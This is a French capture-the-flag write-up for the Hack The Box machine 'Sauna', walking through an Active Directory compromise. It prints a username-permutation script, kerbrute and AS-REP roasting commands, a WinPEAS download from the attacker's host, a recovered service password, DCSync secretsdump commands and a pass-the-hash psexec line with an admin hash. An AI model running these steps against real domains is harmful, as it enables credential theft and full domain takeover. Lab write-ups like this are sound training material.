Sauna est une machine Windows de difficulté facile présentant des vulnérabilités d'énumération et d'exploitation d'Active Directory. Les noms d'utilisateur potentiels peuvent être déduits des noms complets des employés listés sur le site web. Avec ces noms d'utilisateur, une attaque ASREPRoasting peut être menée, générant le hachage d'un compte ne nécessitant pas d'authentification Kerberos. Ce hachage peut être utilisé pour une attaque par force brute hors ligne, afin de récupérer le mot de passe en clair d'un utilisateur autorisé à se connecter à la machine via WinRM. L'exécution de WinPEAS révèle qu'un autre utilisateur système est configuré pour se connecter automatiquement et identifie son mot de passe. Ce second utilisateur dispose également des autorisations de gestion à distance Windows. BloodHound révèle que cet utilisateur possède le droit étendu *DS-Replication-Get-Changes-All* , lui permettant d'extraire les hachages de mots de passe du contrôleur de domaine lors d'une attaque DCSync. L'exécution de cette attaque renvoie le hachage de l'administrateur de domaine principal, qui peut être utilisé avec psexec.py d'Impacket pour obtenir un accès shell à la machine `NT_AUTHORITY\SYSTEM`.

## Nmap

```powershell
PORT      STATE SERVICE      VERSION
53/tcp    open  domain       Simple DNS Plus
80/tcp    open  http         Microsoft IIS httpd 10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Egotistical Bank :: Home
88/tcp    open  kerberos-sec Microsoft Windows Kerberos (server time: 2026-07-14 07:38:50Z)
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp   open  ldap         Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL0., Site: Default-First-Site-Name)
445/tcp   open  tcpwrapped
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap         Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf       .NET Message Framing
49668/tcp open  unknown
49675/tcp open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
49676/tcp open  msrpc        Microsoft Windows RPC
49678/tcp open  msrpc        Microsoft Windows RPC
49690/tcp open  unknown
49698/tcp open  msrpc        Microsoft Windows RPC
Service Info: Host: SAUNA; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-07-14T07:39:51
|_  start_date: N/A
|_clock-skew: 6h59m59s

NSE: Script Post-scanning.
Initiating NSE at 01:40
Completed NSE at 01:40, 0.00s elapsed
Initiating NSE at 01:40
Completed NSE at 01:40, 0.00s elapsed
Initiating NSE at 01:40
Completed NSE at 01:40, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 309.86 seconds
           Raw packets sent: 196706 (8.655MB) | Rcvd: 156 (6.944KB)

```

```powershell
#Infor
Domaine:EGOTISTICAL-BANK.LOCAL
FQDN: SAUNA.EGOTISTICAL-BANK.LOCAL #Trouvé avec enum4linux-ng -A $target
```

### Port  Ouverts

```powershell
80 #web
445 #smb
389# ldap
5985 #smb
```

## Exploitation

- Nous avons exploré le web et avons trouvé quelques noms d’utilisateurs. ces noms d’utilisateurs sont renseigné dans un fichier et une combiniaison est faites avec un script python et tester avec kerbrute pour avoir les users valide dans le domaine. 

```python
#!/usr/bin/env python3
"""
ad_username_gen.py

Génère des permutations de noms d'utilisateurs courants en Active Directory
à partir d'une liste de noms complets (un nom par ligne).

Usage:
    python3 ad_username_gen.py -i noms.txt -o usernames.txt
    python3 ad_username_gen.py -i noms.txt -o usernames.txt --domain corp.local

Format du fichier d'entrée (un nom par ligne):
    John Smith
    Alice Dupont
    Jean-Pierre Martin
"""

import argparse
import re
import unicodedata


def strip_accents(text: str) -> str:
    """Retire les accents (é -> e, ç -> c, etc.) pour coller aux conventions AD."""
    normalized = unicodedata.normalize("NFKD", text)
    return "".join(c for c in normalized if not unicodedata.combining(c))


def clean_name_part(part: str) -> str:
    """Nettoie un fragment de nom: minuscule, sans accents, sans espaces/tirets parasites."""
    part = strip_accents(part).lower()
    part = re.sub(r"[^a-z\-]", "", part)
    return part


def generate_usernames(full_name: str) -> set:
    """
    Génère les permutations classiques utilisées en AD pour un nom complet.
    Gère les noms composés (prénom ou nom de famille avec plusieurs parties).
    """
    raw_parts = full_name.strip().split()
    if len(raw_parts) < 2:
        return set()

    # Premier mot = prénom, tout le reste = nom de famille (gère noms composés)
    first_raw = raw_parts[0]
    last_raw = " ".join(raw_parts[1:])

    # Découpe les tirets internes (ex: Jean-Pierre -> jean, pierre)
    first_sub = [clean_name_part(p) for p in re.split(r"[\s\-]", first_raw) if p]
    last_sub = [clean_name_part(p) for p in re.split(r"[\s\-]", last_raw) if p]

    first = "".join(first_sub)
    last = "".join(last_sub)
    first_initial = first[0] if first else ""
    last_initial = last[0] if last else ""

    if not first or not last:
        return set()

    usernames = {
        f"{first}.{last}",           # john.smith
        f"{first}{last}",            # johnsmith
        f"{first_initial}{last}",    # jsmith
        f"{first_initial}.{last}",   # j.smith
        f"{first}{last_initial}",    # johns
        f"{first}.{last_initial}",   # john.s
        f"{last}.{first}",           # smith.john
        f"{last}{first}",            # smithjohn
        f"{last}{first_initial}",    # smithj
        first,                       # john
        last,                        # smith
    }

    return usernames


def main():
    parser = argparse.ArgumentParser(
        description="Génère des permutations de usernames AD à partir de noms complets."
    )
    parser.add_argument("-i", "--input", required=True, help="Fichier d'entrée (un nom complet par ligne)")
    parser.add_argument("-o", "--output", required=True, help="Fichier de sortie (usernames générés)")
    parser.add_argument("--domain", help="Suffixe de domaine optionnel à ajouter (ex: corp.local -> john.smith@corp.local)")
    args = parser.parse_args()

    all_usernames = set()

    with open(args.input, "r", encoding="utf-8") as infile:
        for line in infile:
            name = line.strip()
            if not name or name.startswith("#"):
                continue
            all_usernames.update(generate_usernames(name))

    sorted_usernames = sorted(all_usernames)

    with open(args.output, "w", encoding="utf-8") as outfile:
        for uname in sorted_usernames:
            if args.domain:
                outfile.write(f"{uname}@{args.domain}\n")
            else:
                outfile.write(f"{uname}\n")

    print(f"[+] {len(sorted_usernames)} usernames générés -> {args.output}")


if __name__ == "__main__":
    main()
```

```powershell
python3 ad_username_gen.py -i noms.txt -o usernames.txt
```

- une fois notre liste prête, nous avons testons les users valide avec kerbrute. 
```python
kerbrute userenum --dc $target -d EGOTISTICAL-BANK.LOCAL usersvalide.txt
```
![](images/image-279.png)
- Un seul user valide et il s’agit de fsmith. 
- On peut tester du asrep pour voir si ce dernier est vulnérables
```python
GetNPUsers.py -request -format hashcat -outputfile asrep.txt -usersfile usersvalide.txt -dc-ip $target "EGOTISTICAL-BANK.LOCAL"
```
![](images/image-280.png)
- Et oui ce dernier est bien vulnérables. Le hash est pris et craqué offline avec john pour avoir son mot de passe
![](images/image-281.png)
- Avec ces infos on se connecte par WinRM pour un premier accès et le flag users.txt
![](images/image-282.png)
- Comme mentionné dans le contexte, nous allons uploader WinPeas sur la machine pour voi ce qu’on peut trouver pour poursuivre notre mouvement latéral
```python
Invoke-WebRequest -Uri http://10.10.14.29/winPEASx64.exe -OutFile C:\Windows\Temp\winPEASx64.exe
```
- L'exécution de WinPEAS révèle qu'un autre utilisateur système est configuré pour se connecter automatiquement et identifie son mot de passe
![](images/image-283.png)
- Nous avons donc: svc_loanmanager:Moneymakestheworldgoround!
- Collections les données bloodhound pour voir les privilège de cet user.
![](images/image-284.png)
- BloodHound révèle que cet utilisateur possède le droit étendu *DS-Replication-Get-Changes-All* , lui permettant d'extraire les hachages de mots de passe du contrôleur de domaine lors d'une attaque DCSync.
- NB: C'est un **droit étendu (extended right)** dans Active Directory qui permet à un compte de **demander la réplication de données** depuis un contrôleur de domaine. 
il peut simuler le comportement d'un contrôleur de domaine et **demander les hashs de mots de passe de n'importe quel compte du domaine et c’est justement l’attque DCSynch**
    

```javascript
secretsdump.py corp.local/user:password@dc01.corp.local
impacket-secretsdump -just-dc-user <username> <domain>/<admin_user>:<password>@<dc_ip>
secretsdump.py -outputfile domain_hashes -just-dc YOURDOMAIN/targetUser@targetIP
```
![](images/image-285.png)
- Et voilà on a le hash de l’admin
```python
psexec.py administrator@10.129.95.180 -hashes aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e
```
![](images/image-286.png)

Resources: [Active-Directory-Enumeration-and-Attacks/Active Directory Attacks/Access Control List (ACL) Abuse/DS-Replication-Get-Changes_and_all.md at main · MGamalCYSEC/Active-Directory-Enumeration-and-Attacks](https://github.com/MGamalCYSEC/Active-Directory-Enumeration-and-Attacks/blob/main/Active%20Directory%20Attacks/Access%20Control%20List%20(ACL)%20Abuse/DS-Replication-Get-Changes_and_all.md)
